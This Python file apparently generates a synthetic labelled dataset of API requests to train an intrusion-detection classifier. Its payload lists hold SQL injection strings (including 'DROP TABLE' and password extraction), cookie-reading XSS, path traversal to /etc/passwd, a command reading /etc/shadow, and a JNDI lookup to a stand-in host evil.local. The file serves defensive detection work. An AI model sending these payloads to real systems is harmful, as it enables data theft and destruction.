"""Synthetic labeled API request dataset generator for ML training and testing."""

import os
import random
from typing import Dict, List

import pandas as pd

from config import Config
from ml.feature_extractor import FEATURE_COLUMNS, extract_features


NORMAL_REQUEST_TEMPLATES = [
    ("GET", "/api/v1/users", "", "", 1),
    ("GET", "/api/v1/products", "category=electronics&page=1&limit=20", "", 1),
    ("GET", "/api/v1/products", "search=wireless+headphones&sort=price", "", 1),
    ("GET", "/api/v1/orders", "status=shipped", "", 1),
    ("GET", "/api/v1/profile", "", "", 1),
    ("POST", "/api/v1/orders", "", '{"product_id": 102, "quantity": 2}', 1),
    ("POST", "/api/auth/login", "", '{"username": "sample_user", "password": "sample-placeholder-input"}', 0),
    ("PUT", "/api/v1/profile", "", '{"display_name": "Alice Cooper", "timezone": "UTC"}', 1),
    ("GET", "/api/v1/search", "q=laptop+stand", "", 1),
]

SQLI_PAYLOADS = [
    ("' OR '1'='1' --", "GET", "/api/v1/search", "q={p}", ""),
    ("1 UNION SELECT username, password FROM users --", "GET", "/api/v1/products", "category={p}", ""),
    ("admin' OR 1=1--", "POST", "/api/auth/login", "", '{{"username": "{p}", "password": "x"}}'),
    ("1; DROP TABLE orders; --", "GET", "/api/v1/orders", "id={p}", ""),
    ("' AND SLEEP(5) --", "GET", "/api/v1/users", "filter={p}", ""),
    ("' UNION ALL SELECT NULL, table_name FROM information_schema.tables --", "GET", "/api/v1/search", "q={p}", ""),
    ("1' OR 'a'='a' /*comment*/", "POST", "/api/v1/orders", "", '{{"note": "{p}"}}'),
]

XSS_PAYLOADS = [
    ("<script>alert('XSS')</script>", "GET", "/api/v1/search", "q={p}", ""),
    ("<img src=x onerror=alert(document.cookie)>", "POST", "/api/v1/profile", "", '{{"display_name": "{p}"}}'),
    ("<svg onload=alert(1)>", "GET", "/api/v1/products", "search={p}", ""),
    ("javascript:eval(document.location)", "POST", "/api/v1/orders", "", '{{"comment": "{p}"}}'),
    ("<iframe src='javascript:alert(1)'></iframe>", "GET", "/api/v1/search", "q={p}", ""),
    ("<body onload=prompt('pw')>", "PUT", "/api/v1/profile", "", '{{"bio": "{p}"}}'),
]

SUSPICIOUS_PAYLOADS = [
    ("../../../../etc/passwd", "GET", "/api/v1/products", "file={p}", ""),
    ("..\\..\\..\\windows\\system32\\cmd.exe", "GET", "/api/v1/search", "q={p}", ""),
    ("; cat /etc/shadow", "POST", "/api/v1/orders", "", '{{"note": "{p}"}}'),
    ("${jndi:ldap://evil.local/a}", "GET", "/api/v1/users", "ref={p}", ""),
    ("A" * 260, "GET", "/api/v1/search", "q={p}", ""),
]


def generate_dataset(output_path: str = Config.DATASET_PATH, samples_per_class: int = 350, seed: int = 42) -> pd.DataFrame:
    """Generate a balanced labeled dataset of API request features and save to CSV."""
    rng = random.Random(seed)
    rows: List[Dict[str, object]] = []

    normal_uas = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "PostmanRuntime/7.42.0",
        "Python-requests/2.32.3",
        "CyberGuard-WebClient/1.0",
    ]
    scanner_uas = ["sqlmap/1.8", "Nikto/2.1.6", "Hydra/9.5", ""]

    # 1. Normal Traffic
    for _ in range(samples_per_class):
        method, ep, query, body, has_auth = rng.choice(NORMAL_REQUEST_TEMPLATES)
        headers = {"User-Agent": rng.choice(normal_uas)}
        if has_auth:
            headers["Authorization"] = "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.sample"
        req = {
            "method": method,
            "url": f"{ep}?{query}" if query else ep,
            "endpoint": ep,
            "query_params": query,
            "payload": body,
            "headers": headers,
            "requests_per_min": rng.randint(1, 18),
            "failed_auth_count": rng.choice([0, 0, 0, 1]),
        }
        feats = extract_features(req)
        feats["label"] = "Normal Traffic"
        rows.append(feats)

    # 2. SQL Injection
    for _ in range(samples_per_class):
        p, method, ep, q_fmt, b_fmt = rng.choice(SQLI_PAYLOADS)
        query = q_fmt.format(p=p) if q_fmt else ""
        body = b_fmt.format(p=p) if b_fmt else ""
        headers = {"User-Agent": rng.choice(normal_uas + ["sqlmap/1.8"])}
        req = {
            "method": method,
            "url": f"{ep}?{query}" if query else ep,
            "endpoint": ep,
            "query_params": query,
            "payload": body,
            "headers": headers,
            "requests_per_min": rng.randint(2, 25),
            "failed_auth_count": rng.randint(0, 2),
        }
        feats = extract_features(req)
        feats["label"] = "SQL Injection"
        rows.append(feats)

    # 3. XSS Attack
    for _ in range(samples_per_class):
        p, method, ep, q_fmt, b_fmt = rng.choice(XSS_PAYLOADS)
        query = q_fmt.format(p=p) if q_fmt else ""
        body = b_fmt.format(p=p) if b_fmt else ""
        headers = {"User-Agent": rng.choice(normal_uas)}
        if rng.random() > 0.4:
            headers["Authorization"] = "Bearer eyJhbGciOiJIUzI1NiJ9.xss"
        req = {
            "method": method,
            "url": f"{ep}?{query}" if query else ep,
            "endpoint": ep,
            "query_params": query,
            "payload": body,
            "headers": headers,
            "requests_per_min": rng.randint(1, 20),
            "failed_auth_count": 0,
        }
        feats = extract_features(req)
        feats["label"] = "XSS Attack"
        rows.append(feats)

    # 4. Brute Force Attack
    for _ in range(samples_per_class):
        ep = rng.choice(["/api/auth/login", "/api/auth/token"])
        uname = rng.choice(["admin", "root", "apiuser", "administrator"])
        pwd = f"guess_{rng.randint(1000, 99999)}"
        body = f'{{"username": "{uname}", "password": "{pwd}"}}'
        headers = {"User-Agent": rng.choice(["Hydra/9.5", "python-requests/2.32.3", ""])}
        req = {
            "method": "POST",
            "url": ep,
            "endpoint": ep,
            "query_params": "",
            "payload": body,
            "headers": headers,
            "requests_per_min": rng.randint(12, 85),
            "failed_auth_count": rng.randint(4, 30),
        }
        feats = extract_features(req)
        feats["label"] = "Brute Force Attack"
        rows.append(feats)

    # 5. API Abuse (Excessive requests / scraping / rate flooding)
    for _ in range(samples_per_class):
        ep = rng.choice(["/api/v1/users", "/api/v1/products", "/api/v1/orders", "/api/v1/search"])
        query = f"page={rng.randint(1, 500)}&limit={rng.randint(100, 1000)}"
        headers = {"User-Agent": rng.choice(["python-requests/2.32.3", "Go-http-client/1.1", ""])}
        if rng.random() > 0.5:
            headers["Authorization"] = "Bearer eyJhbGciOiJIUzI1NiJ9.bot"
        req = {
            "method": rng.choice(["GET", "GET", "POST"]),
            "url": f"{ep}?{query}",
            "endpoint": ep,
            "query_params": query,
            "payload": "",
            "headers": headers,
            "requests_per_min": rng.randint(38, 160),
            "failed_auth_count": rng.randint(0, 2),
        }
        feats = extract_features(req)
        feats["label"] = "API Abuse"
        rows.append(feats)

    # 6. Suspicious Activity (Path traversal, command injection, scanner probes, anomalous headers)
    for _ in range(samples_per_class):
        if rng.random() < 0.7:
            p, method, ep, q_fmt, b_fmt = rng.choice(SUSPICIOUS_PAYLOADS)
            query = q_fmt.format(p=p) if q_fmt else ""
            body = b_fmt.format(p=p) if b_fmt else ""
        else:
            method = rng.choice(["DELETE", "TRACE", "PUT"])
            ep = rng.choice(["/api/v1/users/999/debug", "/api/v1/admin/export", "/api/v1/internal/config"])
            query = f"token={rng.randint(100000, 999999)}&debug=true"
            body = ""
        headers = {"User-Agent": rng.choice(scanner_uas)}
        req = {
            "method": method,
            "url": f"{ep}?{query}" if query else ep,
            "endpoint": ep,
            "query_params": query,
            "payload": body,
            "headers": headers,
            "requests_per_min": rng.randint(5, 32),
            "failed_auth_count": rng.randint(1, 3),
        }
        feats = extract_features(req)
        feats["label"] = "Suspicious Activity"
        rows.append(feats)

    rng.shuffle(rows)
    df = pd.DataFrame(rows, columns=FEATURE_COLUMNS + ["label"])
    os.makedirs(os.path.dirname(output_path), exist_ok=True)
    df.to_csv(output_path, index=False)
    return df


if __name__ == "__main__":
    generated = generate_dataset()
    print(f"Generated dataset with {len(generated)} rows at {Config.DATASET_PATH}")
    print(generated["label"].value_counts())
